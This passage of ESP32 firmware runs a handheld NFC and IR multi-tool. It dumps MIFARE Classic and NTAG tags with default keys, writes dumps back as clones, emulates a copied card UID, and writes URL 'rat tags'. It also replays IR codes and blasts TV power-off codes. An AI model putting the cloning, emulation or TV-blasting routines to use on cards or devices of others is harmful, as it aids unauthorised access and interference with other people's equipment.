      canvas.setTextColor(layerCol[L_NFC]); canvas.drawString("TAG FOUND", 6, 6);
      canvas.setTextColor(theme.text); canvas.drawString("UID " + uidHex(uid, ul), 6, 30);
      canvas.drawString(String(ul) + "-byte", 6, 48);
      canvas.setTextColor(dflt ? TFT_RED : theme.text); canvas.drawString(typ, 6, 66);
      canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-12);
      canvas.pushSprite(0, 0);
      logCapture("nfc", uidHex(uid, ul) + typ);
      if (dflt) trackerAlert();
      delay(900);
    }
    if (backPressed()) break;
  }
}

void nfcDump() {
  if (!sdReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("need SD card", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1500); return; }
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("present tag to dump...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  uint8_t uid[7], ul;
  if (!nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 6000)) return;
  String fn = "/nfc_"; for (int i=0;i<ul;i++){ if(uid[i]<16) fn+="0"; fn+=String(uid[i],HEX); } fn += ".txt";
  File f = SD.open(fn, FILE_WRITE);
  if (f) f.println("UID " + uidHex(uid, ul));
  uint8_t key[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  int blocks = 0;
  if (ul == 4) {                                   // MIFARE Classic 1K
    for (int sec=0; sec<16; sec++) {
      if (nfc.mifareclassic_AuthenticateBlock(uid, ul, sec*4, 0, key)) {
        for (int b=0;b<4;b++) { uint8_t d[16];
          if (nfc.mifareclassic_ReadDataBlock(sec*4+b, d)) { String ln="B"+String(sec*4+b)+": ";
            for(int k=0;k<16;k++){ if(d[k]<16)ln+="0"; ln+=String(d[k],HEX)+" "; } if(f) f.println(ln); blocks++; } }
      }
      canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
      canvas.drawString("dumping Classic...", 6, 6); canvas.drawString("sector "+String(sec)+"/16  blk:"+String(blocks), 6, 30); canvas.pushSprite(0,0);
    }
  } else {                                          // NTAG / Ultralight
    for (int p=0;p<231;p++) { uint8_t d[4];
      if (nfc.mifareultralight_ReadPage(p, d)) { String ln="P"+String(p)+": ";
        for(int k=0;k<4;k++){ if(d[k]<16)ln+="0"; ln+=String(d[k],HEX)+" "; } if(f) f.println(ln); blocks++; } else break;
      if (p%8==0){ canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM); canvas.drawString("dumping NTAG...", 6, 6); canvas.drawString("page "+String(p)+"  blk:"+String(blocks), 6, 30); canvas.pushSprite(0,0); }
    }
  }
  if (f) f.close();
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_GREEN); canvas.setTextDatum(TL_DATUM);
  canvas.drawString("dumped " + String(blocks) + " blocks", 6, 20);
  canvas.setTextColor(theme.text); canvas.drawString(fn, 6, 44); canvas.drawString("back=exit", 6, SCR_H-12);
  canvas.pushSprite(0,0);
  while (true) { readEncoder(); if (backPressed()) break; delay(20); }
}

void nfcRatTag() {
  char url[] = "youtube.com/@cyberchuck01";
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("RAT TAG writer", 6, 6);
    canvas.setTextColor(theme.text);
    canvas.drawString("writes NDEF URL:", 6, 28);
    canvas.drawString(String(url), 6, 44);
    canvas.drawString("tap a blank NTAG...", 6, 70);
    canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0, 0);
    uint8_t uid[7], ul;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 800)) {
      bool ok = (ul == 7) && nfc.ntag2xx_WriteNDEFURI(NDEF_URIPREFIX_HTTPS, url, 48);
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
      if (ok) { canvas.setTextColor(TFT_GREEN); canvas.drawString("TAGGED!", SCR_W/2, SCR_H/2); logCapture("nfc", "wrote RatTag NDEF"); }
      else    { canvas.setTextColor(TFT_RED);   canvas.drawString("write failed", SCR_W/2, SCR_H/2-10); canvas.setTextColor(theme.text); canvas.drawString("needs a blank NTAG21x", SCR_W/2, SCR_H/2+14); }
      canvas.pushSprite(0,0); delay(1600);
    }
    if (backPressed()) break;
  }
}

// Write a free-text NDEF Text record to an NTAG21x
void nfcWriteMsg() {
  char msg[60] = "";
  textEntry("NFC message:", msg, 60);
  if (!strlen(msg)) return;
  int tlen = strlen(msg);
  uint8_t nd[200]; int n = 0;
  int payload = 1 + 2 + tlen;              // status + "en" + text
  int rec = 4 + payload;                   // D1 01 PL 54 + payload
  nd[n++] = 0x03; nd[n++] = (uint8_t)rec;   // NDEF TLV + length
  nd[n++] = 0xD1; nd[n++] = 0x01; nd[n++] = (uint8_t)payload; nd[n++] = 0x54;  // text record
  nd[n++] = 0x02; nd[n++] = 'e'; nd[n++] = 'n';
  for (int i=0;i<tlen;i++) nd[n++] = (uint8_t)msg[i];
  nd[n++] = 0xFE;                           // terminator
  while (n % 4) nd[n++] = 0x00;
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("NFC write message", 6, 6);
    canvas.setTextColor(theme.text); canvas.drawString(String(msg).substring(0,22), 6, 28);
    canvas.drawString("tap NTAG to write...", 6, 52); canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    uint8_t uid[7], ul;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 800)) {
      bool ok = (ul == 7);
      for (int pg=0; ok && pg*4 < n; pg++) ok = nfc.ntag2xx_WritePage(4+pg, &nd[pg*4]);
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
      if (ok) { canvas.setTextColor(TFT_GREEN); canvas.drawString("WRITTEN", SCR_W/2, SCR_H/2); logCapture("nfc","wrote msg"); }
      else { canvas.setTextColor(TFT_RED); canvas.drawString("write failed", SCR_W/2, SCR_H/2-8); canvas.setTextColor(theme.text); canvas.drawString("needs blank NTAG21x", SCR_W/2, SCR_H/2+14); }
      canvas.pushSprite(0,0); delay(1600);
    }
    if (backPressed()) break;
  }
}

// Read an NDEF Text (or URI) record off a tag and show it
void nfcReadMsg() {
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("NFC read message", 6, 6);
    canvas.setTextColor(theme.text); canvas.drawString("tap a tag...", 6, 30); canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    uint8_t uid[7], ul;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 800)) {
      uint8_t buf[160]; int bn = 0;
      for (int i=0;i<40;i++){ uint8_t d[4]; if(!nfc.mifareultralight_ReadPage(4+i, d)) break; for(int k=0;k<4;k++) buf[bn++]=d[k]; }
      String out = "(no NDEF)";
      int i = 0;
      while (i < bn) {
        uint8_t t = buf[i];
        if (t==0x00) { i++; continue; }
        if (t==0xFE) break;
        if (i+1 >= bn) break;
        int len = buf[i+1]; int rec = i+2;
        if (t==0x03 && rec+4 <= bn) {
          uint8_t tlen2 = buf[rec+1]; uint8_t pl = buf[rec+2]; uint8_t type = buf[rec+3];
          int pstart = rec + 3 + tlen2;
          if (type=='T') { uint8_t st=buf[pstart]; int ll=st&0x3F; int ts=pstart+1+ll; int tl=pl-1-ll; out=""; for(int k=0;k<tl && ts+k<bn;k++) out+=(char)buf[ts+k]; }
          else if (type=='U') { uint8_t pre=buf[pstart]; out=(pre==0x04?"https://":pre==0x02?"http://":""); for(int k=1;k<pl && pstart+k<bn;k++) out+=(char)buf[pstart+k]; }
          break;
        }
        i += 2 + len;
      }
      canvas.fillSprite(TFT_BLACK); canvas.setTextColor(layerCol[L_NFC]); canvas.setTextDatum(TL_DATUM);
      canvas.drawString("MESSAGE:", 6, 6); canvas.setTextColor(theme.text);
      for (int ln=0; ln<7 && ln*26 < (int)out.length(); ln++) canvas.drawString(out.substring(ln*26,(ln+1)*26), 6, 26+ln*16);
      if (out.length()==0) canvas.drawString("(empty)", 6, 26);
      canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-12);
      canvas.pushSprite(0,0);
      logCapture("nfc", "read: " + out);
      delay(1400);
    }
    if (backPressed()) break;
  }
}

// Parse the hex bytes after a ':' in a dump line ("B5: 0a 1b ...") into out[].
int parseHexLine(const String& line, uint8_t* out, int maxn) {
  int c = line.indexOf(':'); if (c < 0) return 0;
  String p = line.substring(c+1); int n = 0, s = 0;
  while (s < (int)p.length() && n < maxn) {
    while (s < (int)p.length() && p[s] == ' ') s++;
    if (s >= (int)p.length()) break;
    int e = s; while (e < (int)p.length() && p[e] != ' ') e++;
    String tok = p.substring(s, e); tok.trim();
    if (tok.length()) out[n++] = (uint8_t)strtol(tok.c_str(), NULL, 16);
    s = e + 1;
  }
  return n;
}

// Write a saved dump back onto a target tag (clone). Data blocks only:
// UID/block-0 and sector trailers are skipped (block 0 needs a "magic" card).
void nfcWriteClone() {
  if (!sdReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("need SD card", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1500); return; }
  String names[40]; int nn = 0;
  File dir = SD.open("/");
  if (dir){ for (File f=dir.openNextFile(); f && nn<40; f=dir.openNextFile()){ if(!f.isDirectory()){
    String nm=f.name(); int sl=nm.lastIndexOf('/'); String base= sl>=0?nm.substring(sl+1):nm;
    if (base.startsWith("nfc_") && base.endsWith(".txt")) names[nn++]=base; } f.close(); } dir.close(); }
  if (nn == 0) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("no dumps on SD", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1500); return; }
  int sel=0; long lp=encoder.getPosition();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p; if (d) sel=(sel+(d>0?1:nn-1))%nn;
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("WRITE CLONE - pick dump", 4, 2);
    int top=sel<9?0:sel-8, yy=16;
    for (int i=top;i<nn && yy<SCR_H-13;i++){ if(i==sel) canvas.fillRect(2,yy-1,SCR_W-4,13,theme.accent);
      canvas.setTextColor(i==sel?TFT_BLACK:theme.text); canvas.drawString((i==sel?">":" ")+names[i].substring(0,26),4,yy); yy+=13; }
    canvas.setTextColor(theme.text); canvas.drawString("click=use  back=exit", 4, SCR_H-11);
    canvas.pushSprite(0,0); readEncoder();
    if (selPressed()) break;
    if (backPressed()) return;
    delay(12);
  }
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
  canvas.setTextColor(TFT_YELLOW); canvas.drawString("CLONE WRITE", SCR_W/2, 28);
  canvas.setTextColor(theme.text); canvas.drawString("only write cards you own", SCR_W/2, 58);
  canvas.drawString("click=go   back=cancel", SCR_W/2, 86); canvas.pushSprite(0,0);
  { bool go=false; while(true){ readEncoder(); if(selPressed()){go=true;break;} if(backPressed()) return; delay(20);} if(!go) return; }
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("present TARGET tag...", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  uint8_t uid[7], ul;
  if (!nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 8000)) {
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.drawString("no tag", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); return; }
  File f = SD.open("/"+names[sel]); if (!f) return;
  uint8_t key[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  int wrote=0, failed=0;
  while (f.available()) {
    String line = f.readStringUntil('\n'); line.trim();
    if (line.startsWith("B")) {
      int blk = line.substring(1, line.indexOf(':')).toInt();
      if (blk == 0 || (blk % 4) == 3) continue;          // skip UID block + sector trailers
      uint8_t data[16]; if (parseHexLine(line, data, 16) == 16) {
        if (nfc.mifareclassic_AuthenticateBlock(uid, ul, blk, 0, key) && nfc.mifareclassic_WriteDataBlock(blk, data)) wrote++; else failed++; }
    } else if (line.startsWith("P")) {
      int pg = line.substring(1, line.indexOf(':')).toInt();
      if (pg < 4) continue;                              // pages 0-3 are locked on normal tags
      uint8_t data[4]; if (parseHexLine(line, data, 4) == 4) {
        if (nfc.ntag2xx_WritePage(pg, data)) wrote++; else failed++; }
    }
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("writing clone...", 6, 6); canvas.drawString("ok:"+String(wrote)+"  fail:"+String(failed), 6, 30); canvas.pushSprite(0,0);
  }
  f.close();
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(wrote?TFT_GREEN:TFT_RED); canvas.setTextDatum(TL_DATUM);
  canvas.drawString("clone written", 6, 14); canvas.setTextColor(theme.text);
  canvas.drawString("blocks ok: "+String(wrote), 6, 38); canvas.drawString("failed: "+String(failed), 6, 58);
  canvas.setTextColor(TFT_DARKGREY); canvas.drawString("UID needs a magic card", 6, 82);
  canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
  logCapture("nfc", "clone wrote="+String(wrote)+" fail="+String(failed));
  while (true) { readEncoder(); if (backPressed()) break; delay(20); }
}

// UID emulation (beta): present a copied UID to a reader via the PN532's raw
// TgInitAsTarget. The PN532 holds only a 3-byte NFCID1, so the emulated UID is
// approximate and won't satisfy readers that verify card data/crypto.
void nfcEmulate() {
  if (!nfcReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("PN532 not ready", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); return; }
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.text); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("present card to COPY UID", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  uint8_t uid[7], ul;
  if (!nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &ul, 8000)) {
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.drawString("no tag", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); return; }
  char uhex[24]; snprintf(uhex,sizeof(uhex),"%02X %02X %02X %02X", uid[0],uid[1],uid[2], ul>3?uid[3]:0);
  // TgInitAsTarget frame (lib prepends the 0xD4 TFI); NFCID1t = uid[0..2]
  uint8_t cmd[] = { 0x8C, 0x00, 0x08,0x00, uid[0],uid[1],uid[2], 0x00,
                    0x01,0xFE,0xA2,0xA3,0xA4,0xA5,0xA6,0xA7,0xC0,0xC1,0xC2,0xC3,0xC4,0xC5,0xC6,0xC7,0xFF,0xFF,
                    0xAA,0x99,0x88,0x77,0x66,0x55,0x44,0x33,0x22,0x11, 0x00,0x00 };
  logCapture("nfc", String("emulate UID ")+uhex);
  while (true) {
    nfc.sendCommandCheckAck(cmd, sizeof(cmd), 800);        // (re)arm target mode
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("EMULATING UID (beta)", 6, 6);
    canvas.setTextColor(theme.text);  canvas.drawString(String(uhex), 6, 30);
    canvas.drawString("hold near a reader", 6, 54);
    canvas.setTextColor(TFT_DARKGREY); canvas.drawString("3-byte NFCID1 - approx", 6, 76);
    canvas.setTextColor(theme.text);  canvas.drawString("back=exit", 6, SCR_H-12);
    canvas.pushSprite(0,0);
    readEncoder();
    if (backPressed()) break;
    delay(40);
  }
  nfc.SAMConfig();                                         // restore reader mode
}

void runNfc() {
  if (!nfcReady) { canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM);
    canvas.drawString("PN532 not ready", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0); delay(1200); screen = SCR_HOME; return; }
  const char* items[] = { "Scan UID", "Dump to SD", "Write clone", "Emulate UID", "Rat Tag (URL)", "Write msg", "Read msg" };
  const int N = 7; int idx = 0; long lp = encoder.getPosition();
  while (true) {
    readEncoder(); long p = encoder.getPosition(); int d = p-lp; lp = p;
    if (d) idx = (idx + (d>0?1:N-1)) % N;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("NFC", 10, 4);
    for (int i=0;i<N;i++){ canvas.setTextColor(i==idx?theme.hi:theme.text);
      canvas.drawString((i==idx?"> ":"  ")+String(items[i]), 10, 26+i*21); }
    canvas.pushSprite(0,0);
    if (selPressed()) {
      if (idx==0) nfcRead(); else if (idx==1) nfcDump(); else if (idx==2) nfcWriteClone();
      else if (idx==3) nfcEmulate(); else if (idx==4) nfcRatTag(); else if (idx==5) nfcWriteMsg(); else nfcReadMsg();
      lp = encoder.getPosition();
    }
    if (backPressed()) { screen = SCR_HOME; return; }
  }
}

// ===========================================================================
//  IR  (Stage 1: capture one code; deepen: library + replay menu)
// ===========================================================================
void initIr() { irrecv.enableIRIn(); irsend.begin(); irsendInv.begin(); }
decode_type_t lastIrType = UNKNOWN;
uint64_t lastIrValue = 0;
uint16_t lastIrBits = 0;

// Learn an IR code (protocol + value), store it, log it
void irCapture() {
  decode_results res;
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("IR capture", 6, 6);
    canvas.setTextColor(theme.text);
    canvas.drawString("point a remote + press", 6, 30);
    if (lastIrValue || lastIrType!=UNKNOWN) {
      canvas.drawString("last: " + String(typeToString(lastIrType).c_str()), 6, 60);
      canvas.drawString("0x" + String((uint32_t)lastIrValue, HEX) + "  " + String(lastIrBits) + "b", 6, 78);
    }
    canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0, 0);
    if (irrecv.decode(&res)) {
      if (res.decode_type != UNKNOWN) { lastIrType=res.decode_type; lastIrValue=res.value; lastIrBits=res.bits;
        logCapture("ir", String(typeToString(lastIrType).c_str())+" 0x"+String((uint32_t)lastIrValue,HEX)); }
      irrecv.resume();
    }
    if (backPressed()) break;
    delay(15);
  }
}

// Resend the last captured code
void irReplay() {
  while (true) {
    readEncoder();
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(theme.accent); canvas.setTextDatum(TL_DATUM);
    canvas.drawString("IR replay", 6, 6); canvas.setTextColor(theme.text);
    if (lastIrValue==0 && lastIrType==UNKNOWN) { canvas.drawString("capture a code first", 6, 34); }
    else {
      canvas.drawString(String(typeToString(lastIrType).c_str()), 6, 34);
      canvas.drawString("0x"+String((uint32_t)lastIrValue,HEX)+"  "+String(lastIrBits)+"b", 6, 52);
      canvas.setTextColor(theme.accent); canvas.drawString("click = SEND", 6, 84);
    }
    canvas.setTextColor(theme.text); canvas.drawString("back=exit", 6, SCR_H-12); canvas.pushSprite(0,0);
    if (selPressed() && !(lastIrValue==0 && lastIrType==UNKNOWN)) {
      irsend.send(lastIrType, lastIrValue, lastIrBits);
      ledsAll(leds.Color(0,40,0)); delay(120); ledsAll(0);
      logCapture("ir", "replay");
    }
    if (backPressed()) break;
    delay(15);
  }
}

// TV-B-Gone style: blast power codes across major TV brands
void irKillTv() {
  struct PC { decode_type_t p; uint64_t d; uint16_t b; };
  static const PC codes[] = {
    {SAMSUNG, 0xE0E040BF, 32}, {SAMSUNG, 0xE0E019E6, 32},
    {NEC, 0x20DF10EF, 32},  {LG, 0x20DF10EF, 32},        // LG power
    {NEC, 0x00FF40BF, 32},  {NEC, 0x04FB08F7, 32},        // generic / Sharp
    {NEC, 0x2FD48B7, 32},   {NEC, 0x57E3E817, 32},        // Toshiba / TCL-Hisense
    {SONY, 0xA90, 12},      {SONY, 0x290A, 15},           // Sony SIRC
    {RC5, 0x100C, 13},      {RC6, 0x0FFF, 20},            // Philips
    {PANASONIC, 0x100BCBD, 48}, {JVC, 0xC5E8, 16},
  };
  const int CN = sizeof(codes)/sizeof(codes[0]);
  irsend.begin();
  for (int round=0; round<3; round++) {
    for (int i=0;i<CN;i++) {
      irsend.send(codes[i].p, codes[i].d, codes[i].b);
      irsendInv.send(codes[i].p, codes[i].d, codes[i].b);     // both polarities
      delay(45);
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
      canvas.setTextColor(TFT_RED); canvas.drawString("KILL TV", SCR_W/2, 48);
      canvas.setTextColor(theme.text); canvas.drawString("blasting "+String(round*CN+i+1)+"/"+String(CN*3), SCR_W/2, 85);
      canvas.drawString("back=stop", SCR_W/2, SCR_H-16);
      canvas.pushSprite(0,0);
      readEncoder(); if (backPressed()) { ledsAll(0); return; }
    }
  }
  canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_GREEN); canvas.setTextDatum(MC_DATUM);
  canvas.drawString("done", SCR_W/2, SCR_H/2); canvas.pushSprite(0,0);
  while (true) { readEncoder(); if (backPressed()) break; delay(20); }
}

// Universal remote: pick a function, blast it across the major brand protocols
// (Samsung / LG-NEC / Sony SIRC / Philips RC5) so it hits whatever's in the room.
void irUniversal() {
  const char* acts[] = { "POWER", "VOL +", "VOL -", "MUTE", "INPUT", "CH +", "CH -" };
  const int AN = 7;
  struct C { decode_type_t p; uint64_t d; uint16_t b; };
  static const C tbl[7][4] = {
    {{SAMSUNG,0xE0E040BF,32},{NEC,0x20DF10EF,32},{SONY,0xA90,12},{RC5,0x100C,13}},   // POWER
    {{SAMSUNG,0xE0E0E01F,32},{NEC,0x20DF40BF,32},{SONY,0x490,12},{RC5,0x1010,13}},   // VOL+
    {{SAMSUNG,0xE0E0D02F,32},{NEC,0x20DFC03F,32},{SONY,0xC90,12},{RC5,0x1011,13}},   // VOL-
    {{SAMSUNG,0xE0E0F00F,32},{NEC,0x20DF906F,32},{SONY,0x290,12},{RC5,0x100D,13}},   // MUTE
    {{SAMSUNG,0xE0E0807F,32},{NEC,0x20DFD02F,32},{SONY,0xA50,12},{RC5,0x1038,13}},   // INPUT
    {{SAMSUNG,0xE0E048B7,32},{NEC,0x20DF00FF,32},{SONY,0x090,12},{RC5,0x1020,13}},   // CH+
    {{SAMSUNG,0xE0E008F7,32},{NEC,0x20DF807F,32},{SONY,0x890,12},{RC5,0x1021,13}},   // CH-
  };
  int idx=0; long lp=encoder.getPosition(); irsend.begin();
  while (true) {
    readEncoder(); long p=encoder.getPosition(); int d=p-lp; lp=p; if(d) idx=(idx+(d>0?1:AN-1))%AN;
    canvas.fillSprite(theme.bg); canvas.setTextDatum(TL_DATUM);
    canvas.setTextColor(theme.accent); canvas.drawString("UNIVERSAL REMOTE", 8, 4);
    canvas.setTextColor(TFT_DARKGREY); canvas.drawString("blasts all brands", 8, 22);
    for (int i=0;i<AN;i++){ canvas.setTextColor(i==idx?theme.hi:theme.text);
      canvas.drawString((i==idx?"> ":"  ")+String(acts[i]), 8, 44+i*16); }
    canvas.setTextColor(theme.text); canvas.drawString("click=send  back=exit", 8, SCR_H-12);
    canvas.pushSprite(0,0);
    if (selPressed()) {
      ledsAll(leds.Color(40,40,0));
      for (int k=0;k<4;k++){ irsend.send(tbl[idx][k].p, tbl[idx][k].d, tbl[idx][k].b);
                             irsendInv.send(tbl[idx][k].p, tbl[idx][k].d, tbl[idx][k].b); delay(40); }
      ledsAll(0); logCapture("ir", String("universal ")+acts[idx]); lp=encoder.getPosition();
    }
    if (backPressed()) break;
  }
}

// Library-free (bit-banged) IR TX on GPIO2 — bypasses the RMT peripheral in
// case the WS2812 driver is holding it. ~38kHz carrier (approx; receivers are
// tolerant). If THIS works when the RMT path doesn't, RMT is the culprit.
bool irInv = false;                        // drive polarity (some boards invert)
void irMark(uint32_t us){ uint32_t t=micros(); while(micros()-t < us){ digitalWrite(PIN_IR_TX, irInv?LOW:HIGH); delayMicroseconds(11); digitalWrite(PIN_IR_TX, irInv?HIGH:LOW); delayMicroseconds(11);} }
void irSpace(uint32_t us){ digitalWrite(PIN_IR_TX, irInv?HIGH:LOW); delayMicroseconds(us); }
void irBangNEC32(uint32_t data){           // Samsung/NEC-style 32-bit frame
  pinMode(PIN_IR_TX,OUTPUT);
  irMark(4500); irSpace(4500);             // leader
  for(int i=31;i>=0;i--){ irMark(560); irSpace(((data>>i)&1)?1690:560); }
  irMark(560); irSpace(0);
}
void irSamsungDirect(){
  pinMode(PIN_IR_TX,OUTPUT);
  // 1) EMIT TEST — slow blink; a phone camera will show the LED glow in
  //    whichever logic level is the active one. No glow at all = dead emitter.
  for(int i=0;i<5;i++){
    digitalWrite(PIN_IR_TX,HIGH);
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM); canvas.setTextColor(TFT_YELLOW);
    canvas.drawString("EMIT TEST - phone cam", SCR_W/2, 40); canvas.setTextColor(theme.text);
    canvas.drawString("pin HIGH", SCR_W/2, 72); canvas.drawString("back=skip", SCR_W/2, SCR_H-16); canvas.pushSprite(0,0);
    delay(300); if(backPressed()) break;
    digitalWrite(PIN_IR_TX,LOW);
    canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_YELLOW); canvas.drawString("EMIT TEST - phone cam", SCR_W/2, 40);
    canvas.setTextColor(theme.text); canvas.drawString("pin LOW", SCR_W/2, 72); canvas.pushSprite(0,0);
    delay(300); if(backPressed()) break;
  }
  // 2) send Samsung power in BOTH polarities (covers an inverted driver)
  bool stop=false;
  for(int pol=0; pol<2 && !stop; pol++){
    irInv = (pol==1);
    for(int r=0;r<8;r++){
      irBangNEC32(0xE0E040BF);
      canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM); canvas.setTextColor(TFT_RED);
      canvas.drawString("SAMSUNG PWR", SCR_W/2, 44);
      canvas.setTextColor(theme.text); canvas.drawString(String(irInv?"inverted":"normal")+" #"+String(r+1), SCR_W/2, 76);
      canvas.drawString("back=stop", SCR_W/2, SCR_H-16); canvas.pushSprite(0,0);
      delay(110); readEncoder(); if(backPressed()){ stop=true; break; }
    }
  }
  irInv=false; digitalWrite(PIN_IR_TX,LOW);
  logCapture("ir","samsung direct both-pol");
}

// ---- IR save/load library on SD (/ir/IR_<n>.ir : "type,value,bits") ----
void irSaveLast(){
  canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(MC_DATUM);
  if(!sdReady){ canvas.setTextColor(TFT_RED); canvas.drawString("no SD card",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  if(lastIrValue==0 && lastIrType==UNKNOWN){ canvas.setTextColor(TFT_RED); canvas.drawString("capture an IR code first",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  SD.mkdir("/ir");
  int idx=1; { File d=SD.open("/ir"); if(d){ for(File x=d.openNextFile();x;x=d.openNextFile()){ String n=x.name(); int u=n.lastIndexOf('_'),dt=n.lastIndexOf('.'); if(u>=0&&dt>u){ int v=n.substring(u+1,dt).toInt(); if(v>=idx) idx=v+1; } x.close(); } d.close(); } }
  String path="/ir/IR_"+String(idx)+".ir";
  File f=SD.open(path,FILE_WRITE);
  if(f){ f.printf("%d,%lu,%d\n",(int)lastIrType,(unsigned long)lastIrValue,(int)lastIrBits); f.close();
    canvas.setTextColor(TFT_GREEN); canvas.drawString("saved",SCR_W/2,SCR_H/2-10); canvas.setTextColor(theme.text); canvas.drawString(path,SCR_W/2,SCR_H/2+12);
    logCapture("ir","saved "+path);
  } else { canvas.setTextColor(TFT_RED); canvas.drawString("save failed",SCR_W/2,SCR_H/2); }
  canvas.pushSprite(0,0);
  while(true){ readEncoder(); if(backPressed())break; delay(20); }
}
void irLibrary(){
  if(!sdReady){ canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM); canvas.drawString("no SD card",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  String names[40]; int n=0;
  File d=SD.open("/ir"); if(d){ for(File x=d.openNextFile();x&&n<40;x=d.openNextFile()){ if(!x.isDirectory()){ String nm=x.name(); int sl=nm.lastIndexOf('/'); names[n++]=sl>=0?nm.substring(sl+1):nm; } x.close(); } d.close(); }
  if(n==0){ canvas.fillSprite(TFT_BLACK); canvas.setTextColor(TFT_RED); canvas.setTextDatum(MC_DATUM); canvas.drawString("no saved IR codes",SCR_W/2,SCR_H/2); canvas.pushSprite(0,0); delay(1300); return; }
  int sel=0; long lp=encoder.getPosition();
  while(true){
    readEncoder(); long p=encoder.getPosition(); int dd=p-lp; lp=p; if(dd) sel=(sel+(dd>0?1:n-1))%n;
    canvas.fillSprite(TFT_BLACK); canvas.setTextDatum(TL_DATUM); canvas.setTextColor(theme.accent); canvas.drawString("IR LIBRARY  "+String(n),4,2);
    int top=sel<9?0:sel-8, yy=16;
    for(int i=top;i<n&&yy<SCR_H-13;i++){ if(i==sel)canvas.fillRect(2,yy-1,SCR_W-4,13,theme.accent); canvas.setTextColor(i==sel?TFT_BLACK:theme.text); canvas.drawString((i==sel?">":" ")+names[i].substring(0,26),4,yy); yy+=13; }
